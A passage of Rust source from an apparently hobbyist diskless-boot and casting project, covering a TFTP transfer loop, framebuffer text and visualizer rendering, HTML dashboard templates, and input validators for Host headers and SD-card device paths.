                // If Raspberry Pi 4 EEPROM or UEFI PXE requested RFC 2347 options (tsize or blksize != 512), send OACK first!
                if wants_tsize || blksize != 512 {
                    let mut oack = Vec::with_capacity(64);
                    oack.extend_from_slice(&TFTP_OP_OACK.to_be_bytes());
                    if wants_tsize {
                        oack.extend_from_slice(b"tsize\0");
                        oack.extend_from_slice(data.len().to_string().as_bytes());
                        oack.push(0);
                    }
                    if blksize != 512 {
                        oack.extend_from_slice(b"blksize\0");
                        oack.extend_from_slice(blksize.to_string().as_bytes());
                        oack.push(0);
                    }
                    let mut oack_acked = false;
                    for _oack_retry in 0..8 {
                        let _ = xfer_sock.send_to(&oack, peer_addr);
                        if let Ok((n, _)) = xfer_sock.recv_from(&mut ack_buf) {
                            if n >= 4 {
                                let op = u16::from_be_bytes([ack_buf[0], ack_buf[1]]);
                                let blk = u16::from_be_bytes([ack_buf[2], ack_buf[3]]);
                                if op == TFTP_OP_ERROR || (op == TFTP_OP_ACK && blk != 0) {
                                    // Client only wanted the tsize OACK probe and aborted cleanly
                                    return;
                                }
                                if op == TFTP_OP_ACK && blk == 0 {
                                    oack_acked = true;
                                    break;
                                }
                            }
                        }
                    }
                    if !oack_acked {
                        return;
                    }
                }

                // Stream RFC 1350/2348 TFTP DATA blocks with 250ms fast-retransmit ACK verification
                let total_blocks = (data.len() / blksize) + 1;
                for idx in 0..total_blocks {
                    let block_num = ((idx + 1) & 0xFFFF) as u16;
                    let start = idx * blksize;
                    let end = (start + blksize).min(data.len());
                    let pkt = build_tftp_data_packet(block_num, &data[start..end]);

                    let mut acked = false;
                    for _retry in 0..12 {
                        let _ = xfer_sock.send_to(&pkt, peer_addr);
                        loop {
                            match xfer_sock.recv_from(&mut ack_buf) {
                                Ok((n, _)) if n >= 4 => {
                                    let op = u16::from_be_bytes([ack_buf[0], ack_buf[1]]);
                                    if op == TFTP_OP_ERROR {
                                        return;
                                    }
                                    if op == TFTP_OP_ACK {
                                        let rx_blk = u16::from_be_bytes([ack_buf[2], ack_buf[3]]);
                                        if rx_blk == block_num {
                                            acked = true;
                                            break;
                                        }
                                        // Ignore duplicate ACK for an older block and keep waiting in the 250ms window
                                        continue;
                                    }
                                }
                                _ => break,
                            }
                        }
                        if acked {
                            break;
                        }
                    }
                    if !acked {
                        return;
                    }
                    if let Ok(mut guard) = state_clone.lock() {
                        guard.tftp_blocks_served = guard.tftp_blocks_served.wrapping_add(1);
                    }
                }
                println!("✅ [ayeOS TFTP] Completed '{filename}' ({} bytes) to {peer_addr}", data.len());
            });
        }
    });
}

// ==============================================================================
// 📺 Direct `/dev/fb0` Sovereign Framebuffer Visualizer & 8×8 Bitmap Font Engine
//    Paints 60fps AyeOS × OxiCast × PhoeniX visuals + casted QWave Markdown
//    directly onto the Raspberry Pi 4 HDMI TV or BLU G75 LCD with ZERO X11/Wayland!
// ==============================================================================

/// Return an 8×8 monochrome bitmap glyph (1 byte per row, MSB = leftmost pixel)
/// for uppercase ASCII, digits, and core punctuation so `/dev/fb0` can render
/// casted QWave Markdown titles & bullet points with zero external font files!
#[inline]
pub const fn glyph_8x8(ch: char) -> [u8; 8] {
    match ch.to_ascii_uppercase() {
        'A' => [0x3C, 0x66, 0x66, 0x7E, 0x66, 0x66, 0x66, 0x00],
        'B' => [0x7C, 0x66, 0x66, 0x7C, 0x66, 0x66, 0x7C, 0x00],
        'C' => [0x3C, 0x66, 0x60, 0x60, 0x60, 0x66, 0x3C, 0x00],
        'D' => [0x78, 0x6C, 0x66, 0x66, 0x66, 0x6C, 0x78, 0x00],
        'E' => [0x7E, 0x60, 0x60, 0x7C, 0x60, 0x60, 0x7E, 0x00],
        'F' => [0x7E, 0x60, 0x60, 0x7C, 0x60, 0x60, 0x60, 0x00],
        'G' => [0x3C, 0x66, 0x60, 0x6E, 0x66, 0x66, 0x3E, 0x00],
        'H' => [0x66, 0x66, 0x66, 0x7E, 0x66, 0x66, 0x66, 0x00],
        'I' => [0x3C, 0x18, 0x18, 0x18, 0x18, 0x18, 0x3C, 0x00],
        'J' => [0x1E, 0x0C, 0x0C, 0x0C, 0x6C, 0x6C, 0x38, 0x00],
        'K' => [0x66, 0x6C, 0x78, 0x70, 0x78, 0x6C, 0x66, 0x00],
        'L' => [0x60, 0x60, 0x60, 0x60, 0x60, 0x60, 0x7E, 0x00],
        'M' => [0x63, 0x77, 0x7F, 0x6B, 0x63, 0x63, 0x63, 0x00],
        'N' => [0x66, 0x76, 0x7E, 0x7E, 0x6E, 0x66, 0x66, 0x00],
        'O' => [0x3C, 0x66, 0x66, 0x66, 0x66, 0x66, 0x3C, 0x00],
        'P' => [0x7C, 0x66, 0x66, 0x7C, 0x60, 0x60, 0x60, 0x00],
        'Q' => [0x3C, 0x66, 0x66, 0x66, 0x6A, 0x6C, 0x36, 0x00],
        'R' => [0x7C, 0x66, 0x66, 0x7C, 0x6C, 0x66, 0x66, 0x00],
        'S' => [0x3C, 0x66, 0x60, 0x3C, 0x06, 0x66, 0x3C, 0x00],
        'T' => [0x7E, 0x18, 0x18, 0x18, 0x18, 0x18, 0x18, 0x00],
        'U' => [0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x3C, 0x00],
        'V' => [0x66, 0x66, 0x66, 0x66, 0x66, 0x3C, 0x18, 0x00],
        'W' => [0x63, 0x63, 0x63, 0x6B, 0x7F, 0x77, 0x63, 0x00],
        'X' => [0x66, 0x66, 0x3C, 0x18, 0x3C, 0x66, 0x66, 0x00],
        'Y' => [0x66, 0x66, 0x66, 0x3C, 0x18, 0x18, 0x18, 0x00],
        'Z' => [0x7E, 0x06, 0x0C, 0x18, 0x30, 0x60, 0x7E, 0x00],
        '0' => [0x3C, 0x66, 0x6E, 0x76, 0x66, 0x66, 0x3C, 0x00],
        '1' => [0x18, 0x38, 0x18, 0x18, 0x18, 0x18, 0x7E, 0x00],
        '2' => [0x3C, 0x66, 0x06, 0x1C, 0x30, 0x60, 0x7E, 0x00],
        '3' => [0x3C, 0x66, 0x06, 0x1C, 0x06, 0x66, 0x3C, 0x00],
        '4' => [0x0C, 0x1C, 0x3C, 0x6C, 0x7E, 0x0C, 0x0C, 0x00],
        '5' => [0x7E, 0x60, 0x7C, 0x06, 0x06, 0x66, 0x3C, 0x00],
        '6' => [0x3C, 0x60, 0x7C, 0x66, 0x66, 0x66, 0x3C, 0x00],
        '7' => [0x7E, 0x06, 0x0C, 0x18, 0x30, 0x30, 0x30, 0x00],
        '8' => [0x3C, 0x66, 0x66, 0x3C, 0x66, 0x66, 0x3C, 0x00],
        '9' => [0x3C, 0x66, 0x66, 0x3E, 0x06, 0x0C, 0x38, 0x00],
        ':' => [0x00, 0x18, 0x18, 0x00, 0x18, 0x18, 0x00, 0x00],
        '-' => [0x00, 0x00, 0x00, 0x7E, 0x00, 0x00, 0x00, 0x00],
        '+' => [0x00, 0x18, 0x18, 0x7E, 0x18, 0x18, 0x00, 0x00],
        '/' => [0x02, 0x06, 0x0C, 0x18, 0x30, 0x60, 0x40, 0x00],
        '.' => [0x00, 0x00, 0x00, 0x00, 0x00, 0x18, 0x18, 0x00],
        '(' => [0x0C, 0x18, 0x30, 0x30, 0x30, 0x18, 0x0C, 0x00],
        ')' => [0x30, 0x18, 0x0C, 0x0C, 0x0C, 0x18, 0x30, 0x00],
        '#' => [0x24, 0x7E, 0x24, 0x24, 0x7E, 0x24, 0x00, 0x00],
        '*' => [0x00, 0x66, 0x3C, 0xFF, 0x3C, 0x66, 0x00, 0x00],
        ' ' => [0x00; 8],
        _ => [0x18, 0x3C, 0x3C, 0x18, 0x00, 0x00, 0x00, 0x00],
    }
}

/// Draw a scaled ASCII string onto a 32-bit BGRA pixel buffer (`width × height`).
pub fn draw_text_bgra(
    buf: &mut [u8],
    width: usize,
    height: usize,
    start_x: usize,
    start_y: usize,
    scale: usize,
    text: &str,
    bgra: [u8; 4],
) {
    let sc = scale.max(1);
    let mut cursor_x = start_x;
    for ch in text.chars() {
        if cursor_x + 8 * sc >= width {
            break;
        }
        let rows = glyph_8x8(ch);
        for (ry, &bits) in rows.iter().enumerate() {
            for rx in 0..8usize {
                if ((bits >> (7 - rx)) & 1) != 0 {
                    for sy in 0..sc {
                        for sx in 0..sc {
                            let px = cursor_x + rx * sc + sx;
                            let py = start_y + ry * sc + sy;
                            if px < width && py < height {
                                let off = (py * width + px) * 4;
                                if off + 4 <= buf.len() {
                                    buf[off..off + 4].copy_from_slice(&bgra);
                                }
                            }
                        }
                    }
                }
            }
        }
        cursor_x += 9 * sc;
    }
}

/// Render a complete 32-bit BGRA frame (`width × height`) of the **AyeOS × OxiCast × PhoeniX
/// Sanctuary Visualizer** (Constellation Ink `#05060A` background, 432 Hz / φ Golden Lissajous
/// ring, 36-band Marine `S+N+T` spectrum bars, and casted QWave Markdown text).
pub fn render_oxicast_fb0_frame(
    state: &AyeosOxicastState,
    width: usize,
    height: usize,
) -> Vec<u8> {
    let w = width.clamp(160, 3840);
    let h = height.clamp(120, 2160);
    let mut buf = vec![0u8; w * h * 4];

    // 1. Constellation Ink background (#05060A -> BGRA [0x0A, 0x06, 0x05, 0xFF])
    for px in buf.chunks_exact_mut(4) {
        px.copy_from_slice(&[0x12, 0x07, 0x05, 0xFF]);
    }

    // 2. Top Sovereign Header Bar
    let header_h = (h / 11).clamp(28, 84);
    for y in 0..header_h {
        for x in 0..w {
            let off = (y * w + x) * 4;
            buf[off..off + 4].copy_from_slice(&[0x24, 0x10, 0x09, 0xFF]);
        }
    }
    let scale = (w / 480).clamp(1, 3);
    draw_text_bgra(
        &mut buf,
        w,
        h,
        16,
        (header_h / 4).max(4),
        scale,
        "AYEOS X OXICAST X PHOENIX TV SANCTUARY - 384KHZ 24-BIT BABBAGE STEPPER",
        [0xC9, 0xE6, 0x62, 0xFF], // Mint #62E6C9 in BGRA
    );

    // 3. 432 Hz / phi (500/809) Integer Parabolic Lissajous Ring
    let cx = (w * 3) / 4;
    let cy = h / 2;
    let radius = (h.min(w) / 5).max(20) as i64;
    let seq_phase = (state.frame_seq as i64 * 512) & 0xFFFF;
    let mut step = 0i64;
    while step < 256 {
        let p_x = ((step * 256) + seq_phase) & 0xFFFF;
        let p_y = (((step * 256 * 500) / 809) + seq_phase) & 0xFFFF;
        let dx = (integer_parabolic_sine_q15(p_x) * radius) >> 15;
        let dy = (integer_parabolic_sine_q15(p_y) * radius) >> 15;
        let px = (cx as i64 + dx).clamp(2, (w as i64) - 3) as usize;
        let py = (cy as i64 + dy).clamp(2, (h as i64) - 3) as usize;
        for oy in 0..3usize {
            for ox in 0..3usize {
                let off = ((py + oy) * w + (px + ox)) * 4;
                if off + 4 <= buf.len() {
                    buf[off..off + 4].copy_from_slice(&[0x5C, 0xB0, 0xE8, 0xFF]); // Gold #E8B05C
                }
            }
        }
        step += 1;
    }

    // 4. Casted QWave Markdown Card (left side)
    draw_text_bgra(
        &mut buf,
        w,
        h,
        24,
        header_h + 24,
        scale,
        &state.markdown_title,
        [0x5C, 0xB0, 0xE8, 0xFF], // Gold
    );
    let mut line_y = header_h + 24 + 14 * scale;
    for line in state.markdown_body.lines().take(8) {
        draw_text_bgra(
            &mut buf,
            w,
            h,
            24,
            line_y,
            scale.max(1),
            line,
            [0xF0, 0xE8, 0xE0, 0xFF],
        );
        line_y += 12 * scale.max(1);
    }

    // 5. 36-Band Marine S + N + T Harmonic Spectrum Bars along bottom
    let bar_zone_h = (h / 4).max(32);
    let bar_slot_w = (w / 38).max(4);
    let bar_w = (bar_slot_w.saturating_sub(2)).max(2);
    for (idx, &energy_q10) in state.bands_q10.iter().enumerate() {
        let bar_h = (((energy_q10 as usize) * bar_zone_h) >> 10).clamp(4, bar_zone_h);
        let x0 = 16 + idx * bar_slot_w;
        let color_bgra = if idx < 12 {
            [0xC9, 0xE6, 0x62, 0xFF] // Mint (Sinusoids)
        } else if idx < 24 {
            [0x5C, 0xB0, 0xE8, 0xFF] // Gold (Velvet Noise)
        } else {
            [0xFF, 0xF0, 0x00, 0xFF] // Cyan #00F0FF (Dirac Transients — Zero Purple)
        };
        for y in (h - bar_h)..h {
            for x in x0..(x0 + bar_w).min(w) {
                let off = (y * w + x) * 4;
                buf[off..off + 4].copy_from_slice(&color_bgra);
            }
        }
    }

    buf
}

/// Convert a 32-bit BGRA buffer (`width * height * 4` bytes) into a 16-bit little-endian `RGB565`
/// buffer (`width * height * 2` bytes) for Raspberry Pi 4 `vc4drmfb` (`bits_per_pixel = 16`).
pub fn bgra32_to_rgb565_le(bgra: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(bgra.len() / 2);
    for px in bgra.chunks_exact(4) {
        let b = (px[0] as u16) >> 3;
        let g = (px[1] as u16) >> 2;
        let r = (px[2] as u16) >> 3;
        let rgb565: u16 = (r << 11) | (g << 5) | b;
        out.extend_from_slice(&rgb565.to_le_bytes());
    }
    out
}

/// Write a rendered frame directly to `/dev/fb0` or `/dev/graphics/fb0` if present.
/// Automatically detects `16bpp` (`RGB565` on Raspberry Pi `vc4drmfb`) vs `32bpp` (`BGRA8888`).
pub fn paint_frame_to_hardware_fb0(state: &AyeosOxicastState) -> bool {
    let mut width = 1920usize;
    let mut height = 1080usize;
    if let Ok(vsize) = fs::read_to_string("/sys/class/graphics/fb0/virtual_size") {
        let mut parts = vsize.trim().split(',');
        if let (Some(w_s), Some(h_s)) = (parts.next(), parts.next()) {
            if let (Ok(w), Ok(h)) = (w_s.parse::<usize>(), h_s.parse::<usize>()) {
                if w >= 160 && h >= 120 {
                    width = w.min(1920);
                    height = h.min(1080);
                }
            }
        }
    }
    let bpp = fs::read_to_string("/sys/class/graphics/fb0/bits_per_pixel")
        .ok()
        .and_then(|s| s.trim().parse::<usize>().ok())
        .unwrap_or(32);

    for fb_path in ["/dev/fb0", "/dev/graphics/fb0"] {
        if let Ok(mut fb) = fs::OpenOptions::new().write(true).open(fb_path) {
            let bgra = render_oxicast_fb0_frame(state, width, height);
            if bpp == 16 {
                let rgb565 = bgra32_to_rgb565_le(&bgra);
                let _ = fb.write_all(&rgb565);
            } else {
                let _ = fb.write_all(&bgra);
            }
            return true;
        }
    }

    // Fallback for diskless PID 1 initramfs when fbcon owns /dev/tty1 before DRM module load:
    if std::process::id() == 1 {
        let mut bars = String::with_capacity(128);
        for &b in state.bands_q10.iter().take(36) {
            let ch = match b {
                0..=180 => '▁',
                181..=320 => '▂',
                321..=460 => '▃',
                461..=600 => '▄',
                601..=740 => '▅',
                741..=880 => '▆',
                _ => '█',
            };
            bars.push(ch);
        }
        let ansi = format!(
            "\x1b[?25l\x1b[2J\x1b[H\
\x1b[48;5;232m\x1b[38;5;86m================================================================================\r\n\
  🌸 ayeOS x OxiCast x PhoeniX TV Sanctuary · DISKLESS MEMNET RAM OS (PID 1)\r\n\
  Audio : {} Hz · {}-bit · Babbage 3-Addition Cubic Stepper · Preset: {}\r\n\
  Mesh  : Mother={} · iPXE Boots={} · TFTP Blocks={}\r\n\
================================================================================\r\n\r\n\
\x1b[38;5;215m  {}\r\n\r\n\
\x1b[38;5;254m{}\r\n\r\n\
\x1b[38;5;86m  Marine S+N+T 36-Band Harmonic Spectrum (432 Hz / phi 500/809):\r\n\
  \x1b[38;5;51m[{}]\x1b[0m\r\n",
            state.sample_rate_hz,
            state.bit_depth,
            state.preset_name,
            state.peer_mother_host,
            state.ipxe_boots_served,
            state.tftp_blocks_served,
            state.markdown_title,
            state.markdown_body.replace('\n', "\r\n  "),
            bars
        );
        for tty_path in ["/dev/tty1", "/dev/tty0", "/dev/console"] {
            if let Ok(mut tty) = fs::OpenOptions::new().write(true).open(tty_path) {
                let _ = tty.write_all(ansi.as_bytes());
                break;
            }
        }
    }
    false
}

/// Render the 60fps HTML5 Canvas + WebAudio + Peer-to-Peer iPXE Dashboard for `/oxicast`.
/// Strictly zero floating-point literals anywhere in the HTML, CSS, or JavaScript.
pub fn render_ayeos_oxicast_html(state: &AyeosOxicastState) -> String {
    let linosv = seed_hash_hex();
    let short_linosv = &linosv[..16];
    format!(
        r#"<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{}</title>
<style>
  * {{ box-sizing: border-box; margin: 0; padding: 0; }}
  body {{
    background: #05060a;
    color: #e8eef7;
    font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
    overflow: hidden;
    height: 100vh;
    display: flex;
    flex-direction: column;
    justify-content: space-between;
  }}
  header {{
    display: flex;
    justify-content: space-between;
    align-items: center;
    padding: 16px 24px;
    background: #0a0d16;
    border-bottom: 2px solid #1e2638;
    z-index: 2;
  }}
  .brand {{
    color: #62e6c9;
    font-weight: 700;
    font-size: 18px;
  }}
  .badges {{
    display: flex;
    gap: 10px;
    align-items: center;
    flex-wrap: wrap;
  }}
  .badge {{
    padding: 6px 12px;
    background: #121826;
    border: 1px solid #2b364f;
    border-radius: 6px;
    color: #e8b05c;
    font-size: 13px;
  }}
  .btn {{
    padding: 8px 14px;
    background: #142234;
    border: 1px solid #62e6c9;
    color: #62e6c9;
    border-radius: 6px;
    cursor: pointer;
    font-family: inherit;
    font-size: 13px;
  }}
  main {{
    position: relative;
    flex: 1;
    display: flex;
    padding: 24px;
    gap: 24px;
    align-items: stretch;
  }}
  #stage-card {{
    width: 48%;
    background: #0a0d16;
    border: 1px solid #243048;
    border-radius: 12px;
    padding: 24px;
    z-index: 2;
    overflow-y: auto;
  }}
  #stage-title {{
    color: #e8b05c;
    font-size: 22px;
    margin-bottom: 14px;
  }}
  #stage-body {{
    white-space: pre-wrap;
    line-height: 24px;
    color: #d7e3f4;
    font-size: 15px;
  }}
  #viz-wrap {{
    flex: 1;
    background: #080b12;
    border: 1px solid #243048;
    border-radius: 12px;
    position: relative;
  }}
  canvas {{
    width: 100%;
    height: 100%;
    display: block;
  }}
  footer {{
    padding: 12px 24px;
    background: #0a0d16;
    border-top: 1px solid #1e2638;
    display: flex;
    justify-content: space-between;
    font-size: 13px;
    color: #9fb0c7;
  }}
</style>
</head>
<body>
<header>
  <div class="brand">🌸 ayeOS × OxiCast × PhoeniX TV Sanctuary · LINOSV {short_linosv}</div>
  <div class="badges">
    <span class="badge" id="rate-badge">384000 Hz · 24-bit · Babbage 3-Add</span>
    <span class="badge" id="ipxe-badge">iPXE Peer Boot Ready (/boot/ayeos.ipxe)</span>
    <button class="btn" onclick="setPreset('velvet_sanctuary')">Velvet</button>
    <button class="btn" onclick="setPreset('liquid_gold')">Liquid Gold</button>
    <button class="btn" onclick="setPreset('riva_cathedral')">Riva Cathedral</button>
    <button class="btn" onclick="flashPxeSd()" id="pxe-sd-btn">⚡ Flash PXE Inoculator SD</button>
    <button class="btn" onclick="toggleAudio()" id="audio-btn">🔊 Listen Live PhoeniX</button>
  </div>
</header>
<main>
  <div id="stage-card">
    <div id="stage-title">{}</div>
    <div id="stage-body">{}</div>
    <div id="fleet-box" style="margin-top:18px;padding-top:14px;border-top:1px solid #1e2638;font-size:13px;color:#62e6c9;">
      🚀 MEMNET Diskless Fleet: Mother Node Active (DHCP Opt43 + TFTP :69 + iPXE :8432 + DNS :53)
    </div>
  </div>
  <div id="viz-wrap">
    <canvas id="viz" width="960" height="540"></canvas>
  </div>
</main>
<footer>
  <span id="telemetry-line">Marine S+N+T · 432 Hz / φ (500/809) · .8a (8a∞) UDP :8432</span>
  <span>Diskless Pi iPXE Chain: http://&lt;peer&gt;:8432/boot/ayeos.ipxe</span>
</footer>
<audio id="phoenix-audio" preload="none"></audio>
<script>
const AYEOS_SESSION_TOKEN = "{}";
let playing = false;
function toggleAudio() {{
  const el = document.getElementById('phoenix-audio');
  const btn = document.getElementById('audio-btn');
  if (!playing) {{
    el.src = '/api/oxicast/stream.wav?t=' + Date.now();
    el.play();
    playing = true;
    btn.textContent = '⏸ Mute PhoeniX Stream';
  }} else {{
    el.pause();
    playing = false;
    btn.textContent = '🔊 Listen Live PhoeniX';
  }}
}}
function setPreset(name) {{
  fetch('/api/oxicast/preset', {{
    method: 'POST',
    headers: {{ 'Authorization': 'Bearer ' + AYEOS_SESSION_TOKEN }},
    body: name
  }});
}}
async function flashPxeSd() {{
  const btn = document.getElementById('pxe-sd-btn');
  btn.textContent = '⏳ Flashing /dev/sda...';
  try {{
    const r = await fetch('/api/ayeos/flash-pxe-sd', {{
      method: 'POST',
      headers: {{ 'Authorization': 'Bearer ' + AYEOS_SESSION_TOKEN }},
      body: '/dev/sda'
    }});
    const j = await r.json();
    btn.textContent = j.ok ? '🟢 PXE SD Ready!' : ('⚠️ ' + (j.error || 'Insert SD Card'));
  }} catch (_e) {{
    btn.textContent = '⚠️ Flash Error';
  }}
}}
const canvas = document.getElementById('viz');
const ctx = canvas.getContext('2d');
let bands = new Array(36).fill(256);
let tick = 0;

async function pollState() {{
  try {{
    const r = await fetch('/api/oxicast/state');
    const st = await r.json();
    if (st && st.ok) {{
      document.getElementById('stage-title').textContent = st.markdown_title;
      document.getElementById('stage-body').textContent = st.markdown_body;
      document.getElementById('rate-badge').textContent =
        st.sample_rate_hz + ' Hz · ' + st.bit_depth + '-bit · ' + st.preset;
      document.getElementById('ipxe-badge').textContent =
        'iPXE Boots: ' + st.ipxe_boots_served + ' · TFTP Blocks: ' + st.tftp_blocks_served;
      if (st.bands_q10) bands = st.bands_q10;
    }}
  }} catch (_e) {{}}
}}
setInterval(pollState, 500);

function draw() {{
  tick = (tick + 1) % 65536;
  const w = canvas.width;
  const h = canvas.height;
  ctx.fillStyle = '#080b12';
  ctx.fillRect(0, 0, w, h);

  const slotW = Math.floor(w / 38);
  const barW = Math.max(4, slotW - 4);
  for (let i = 0; i < 36; i++) {{
    const e = bands[i] || 200;
    const bh = Math.floor((e * h) / 1400);
    const x = 16 + i * slotW;
    const y = h - bh - 16;
    ctx.fillStyle = (i < 12) ? '#62e6c9' : ((i < 24) ? '#e8b05c' : '#00f0ff');
    ctx.fillRect(x, y, barW, bh);
  }}
  requestAnimationFrame(draw);
}}
requestAnimationFrame(draw);
</script>
</body>
</html>"#,
        html_escape_str(&state.receiver_name),
        html_escape_str(&state.markdown_title),
        html_escape_str(&state.markdown_body),
        json_escape_str(&state.session_token),
    )
}

/// Build the JSON manifest of Universal OxiCast Receivers across physical cable links
/// (`HDMI`, `DVI-D`, `USB-C DisplayPort Alt-Mode`, `/dev/fb0` DRM/KMS) and wireless TV protocols
/// (`Miracast WFD + UIBC`, `AirPlay`, `Chromecast`, `UPnP/DLNA`, `Matter`).
pub fn build_universal_receivers_json(default_host_port: &str) -> String {
    let kvm_host = std::env::var("RUSTYKVM_HOST")
        .unwrap_or_else(|_| crate::desktop::DEFAULT_RUSTYKVM_ADDR.to_string());
    format!(
        r#"{{"ok":true,"hub_host":"{}","kvm_bridge":"{}","receivers":[{{"id":"rx-ayekvm-minisforum","name":"RustyNanoKVM (ayekvm · Minisforum HDMI-In + USB-HID)","physical_link":"hdmi_tmds","protocol":"rusty_nanokvm_bridge","resolution":"1920x1080@60Hz","reverse_hid":true,"latency_ms_pq":"16/1","url":"http://{}/rx.html"}},{{"id":"rx-bedroom-pi4-hdmi","name":"Master Bedroom Raspberry Pi 4 (/dev/fb0 DRM-KMS HDMI + iPXE)","physical_link":"drm_kms_fb0","protocol":"sovereign_wupz64","resolution":"1920x1080@60Hz","reverse_hid":true,"latency_ms_pq":"17/2","url":"http://{}/oxicast/rx"}},{{"id":"rx-usbc-dp-portable","name":"Bedroom USB-C DisplayPort Alt-Mode Dock & Touch Monitor","physical_link":"usb_c_dp_alt_mode","protocol":"sovereign_wupz64","resolution":"2560x1440@60Hz","reverse_hid":true,"latency_ms_pq":"8/1","url":"http://{}/oxicast/rx?link=usbc_dp"}},{{"id":"rx-dvi-workstation","name":"Classic DVI-D Secondary Monitor (Passive HDMI-to-DVI TMDS)","physical_link":"dvi_digital","protocol":"sovereign_wupz64","resolution":"1920x1200@60Hz","reverse_hid":true,"latency_ms_pq":"8/1","url":"http://{}/oxicast/rx?link=dvi"}},{{"id":"rx-smarttv-miracast","name":"Smart TV · Miracast WFD (:7236) + UIBC Mouse/Key Return","physical_link":"wireless_lan","protocol":"miracast_wfd_uibc","resolution":"1920x1080@60Hz","reverse_hid":true,"latency_ms_pq":"45/2","url":"http://{}/oxicast/rx?proto=miracast"}},{{"id":"rx-smarttv-upnp-airplay-cast","name":"Smart TV · AirPlay (:7000) / Chromecast (:8009) / UPnP DLNA (:1900)","physical_link":"wireless_lan","protocol":"upnp_dlna_avtransport","resolution":"1920x1080@60Hz","reverse_hid":false,"latency_ms_pq":"32/1","url":"http://{}/oxicast/rx?proto=upnp"}}]}}"#,
        json_escape_str(default_host_port),
        json_escape_str(&kvm_host),
        json_escape_str(&kvm_host),
        json_escape_str(default_host_port),
        json_escape_str(default_host_port),
        json_escape_str(default_host_port),
        json_escape_str(default_host_port),
        json_escape_str(default_host_port),
    )
}

/// Render the zero-float Universal OxiCast Receiver Portal (`/oxicast/rx`) for Raspberry Pi,
/// Smart TVs (Miracast / AirPlay / Chromecast / UPnP), USB-C DP monitors, and laptops.
pub fn render_universal_rx_html(state: &AyeosOxicastState) -> String {
    let raw_kvm_host = std::env::var("RUSTYKVM_HOST")
        .unwrap_or_else(|_| crate::desktop::DEFAULT_RUSTYKVM_ADDR.to_string());
    let kvm_host = sanitize_host_header(&raw_kvm_host, crate::desktop::DEFAULT_RUSTYKVM_ADDR);
    format!(
        r#"<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>📺 OxiCast Universal Receiver · {}</title>
<style>
  * {{ box-sizing: border-box; margin: 0; padding: 0; }}
  body {{ background: #05060a; color: #e6edf3; font-family: ui-monospace, monospace; min-height: 100vh; display: flex; flex-direction: column; }}
  header {{ background: #0a0d16; border-bottom: 1px solid #1e2638; padding: 10px 18px; display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 10px; }}
  .title {{ color: #62e6c9; font-weight: 700; font-size: 15px; }}
  .badge {{ background: #111827; border: 1px solid #28354e; color: #e8b05c; padding: 3px 9px; border-radius: 6px; font-size: 11px; }}
  main {{ flex: 1; display: grid; grid-template-columns: 1fr 360px; gap: 12px; padding: 12px; }}
  .stage {{ background: #020305; border: 2px solid #222c42; border-radius: 8px; display: flex; align-items: center; justify-content: center; overflow: hidden; position: relative; }}
  .stage img {{ width: 100%; height: auto; display: block; }}
  .sidebar {{ background: #0a0d16; border: 1px solid #1e2638; border-radius: 8px; padding: 12px; display: flex; flex-direction: column; gap: 10px; font-size: 12px; }}
  .rx-card {{ background: #05060a; border: 1px solid #1e2638; border-radius: 6px; padding: 8px; }}
  .rx-name {{ color: #00f0ff; font-weight: 700; }}
</style>
</head>
<body>
<header>
  <span class="title">📺 OXICAST UNIVERSAL RECEIVER · HDMI / DVI / USB-C DP / MIRACAST / AIRPLAY / CHROMECAST / UPNP</span>
  <div style="display:flex;gap:8px;flex-wrap:wrap;">
    <span class="badge">KVM Source: {} (ayekvm)</span>
    <span class="badge">Audio: PhoeniX 432Hz (.8a∞)</span>
    <span class="badge">Reverse-HID &amp; UIBC: ARMED</span>
  </div>
</header>
<main>
  <div class="stage">
    <img id="rxImg" src="http://{}/api/stream/mjpeg?width=1920&amp;height=1080&amp;quality=80" alt="Live OxiCast HDMI Stream" />
  </div>
  <aside class="sidebar">
    <div class="rx-card"><div class="rx-name">🍓 Raspberry Pi DRM/KMS &amp; iPXE</div><div>Direct /dev/fb0 scanout + /dev/input Reverse-HID</div></div>
    <div class="rx-card"><div class="rx-name">🔌 USB-C DisplayPort Alt-Mode</div><div>Single-cable 4K60 DP video + USB 2/3 touch/HID return</div></div>
    <div class="rx-card"><div class="rx-name">📺 Miracast WFD (:7236 + UIBC)</div><div>Wi-Fi Direct MPEG-TS + TV USB mouse/remote return</div></div>
    <div class="rx-card"><div class="rx-name">📡 AirPlay / Chromecast / UPnP DLNA</div><div>mDNS + SSDP SetAVTransportURI Smart TV casting</div></div>
  </aside>
</main>
</body>
</html>"#,
        html_escape_str(&state.receiver_name),
        html_escape_str(&kvm_host),
        html_escape_str(&kvm_host),
    )
}

const SEC_HDRS: &str = "X-Content-Type-Options: nosniff\r\nX-Frame-Options: DENY\r\nReferrer-Policy: no-referrer\r\n";
const MAX_MEMNET_REGISTERED_NODES: usize = 256;

/// `AYE-AUDIT-13`: Strictly validate untrusted HTTP `Host:` headers before interpolating into
/// `#!ipxe` or bash provisioning scripts (`/boot/flash-ayeos-pi4.sh`). Allows ONLY `[A-Za-z0-9.-]`
/// plus an optional `:port` (`1..=65535`); falls back to `default_host_port` on any metacharacter.
pub fn sanitize_host_header(raw: &str, default_host_port: &str) -> String {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 128 {
        return default_host_port.to_string();
    }
    let (host, port_opt) = match trimmed.split_once(':') {
        Some((h, p)) => (h, Some(p)),
        None => (trimmed, None),
    };
    if host.is_empty()
        || host.starts_with('.')
        || host.starts_with('-')
        || host.contains("..")
        || !host
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-')
    {
        return default_host_port.to_string();
    }
    if let Some(p) = port_opt {
        if p.parse::<u16>().ok().filter(|&v| v > 0).is_none() {
            return default_host_port.to_string();
        }
    }
    trimmed.to_string()
}

/// `AYE-AUDIT-12`: Strict allowlist for removable SD-card target devices (ONLY `/dev/sd[a-z]`
/// or `/dev/mmcblk[0-9]`). Blocks `/dev/nvme*`, CLI flag injection (`--...`), `..`, and shell chars.
pub fn is_valid_sd_block_device(dev: &str) -> bool {
    let b = dev.as_bytes();
    if b.len() == 8 && &b[..7] == b"/dev/sd" && b[7].is_ascii_lowercase() {
        return true;
    }
